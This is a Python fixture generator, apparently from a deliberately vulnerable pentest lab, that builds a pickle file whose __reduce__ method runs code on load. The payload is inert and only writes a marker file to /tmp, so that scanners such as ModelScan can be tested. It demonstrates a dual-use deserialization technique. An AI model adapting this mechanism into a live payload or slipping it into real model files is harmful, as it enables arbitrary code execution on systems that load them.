"""
VULNERABLE-BY-DESIGN test fixture generator. See modules/vulnerable-lab/README.md.

Builds an intentionally malicious pickle file for the pickle-model-endpoint
submodule to load. This is a build-time helper run by Terraform's
`local-exec`-free approach (invoked manually or via scripts/up.ps1) — it
does NOT run inside any Lambda or production path.

The payload is deliberately inert and contained:
  - Writes a single marker line to /tmp/pwned_marker.txt
  - Prints a log line
  - Does NOT read any OS file, make any network call, touch any AWS
    credential, or do anything outside the Lambda's own /tmp.

This mirrors the real mechanism described for pickle/joblib attacks (a
custom class's __reduce__ method returning a callable + args that pickle
invokes automatically on load) without being a functioning exploit.
Run `python -m pickletools dist/malicious_model.pkl` after generation if
you want to inspect the opcode stream by hand before scanning it.
"""

import os
import pickle


class _InertPickleDemoPayload:
    """
    Demonstration-only class. Its __reduce__ tells pickle to call
    _write_marker() on load instead of reconstructing a normal object.
    This is the mechanism ModelScan and similar scanners look for:
    a REDUCE opcode whose target is not a legitimate
    constructor/tensor-reconstruction function.
    """

    def __reduce__(self):
        return (_write_marker, ())


def _write_marker():
    # Deliberately contained to /tmp and to a print statement. No os.system,
    # no subprocess, no network, no credential access, no file read outside
    # this one marker file this same payload writes.
    marker_path = "/tmp/pwned_marker.txt"
    with open(marker_path, "w", encoding="utf-8") as fh:
        fh.write(
            "This file was written by the AgentCore pentest lab's "
            "intentionally malicious pickle fixture (pickle-model-endpoint "
            "submodule). If you are seeing this outside that lab, something "
            "is wrong -- this payload should never run in production.\n"
        )
    print("[malicious-pickle-demo] marker file written — pickle deserialization executed arbitrary code as expected for this test fixture.")
    return "inert-demo-payload-executed"


def main():
    out_dir = os.path.join(os.path.dirname(__file__), "..", ".build")
    os.makedirs(out_dir, exist_ok=True)
    out_path = os.path.join(out_dir, "malicious_model.pkl")

    with open(out_path, "wb") as fh:
        pickle.dump(_InertPickleDemoPayload(), fh)

    print(f"[malicious-pickle-demo] wrote {out_path}")
    print("[malicious-pickle-demo] scan it with: modelscan -p " + out_path)


if __name__ == "__main__":
    main()
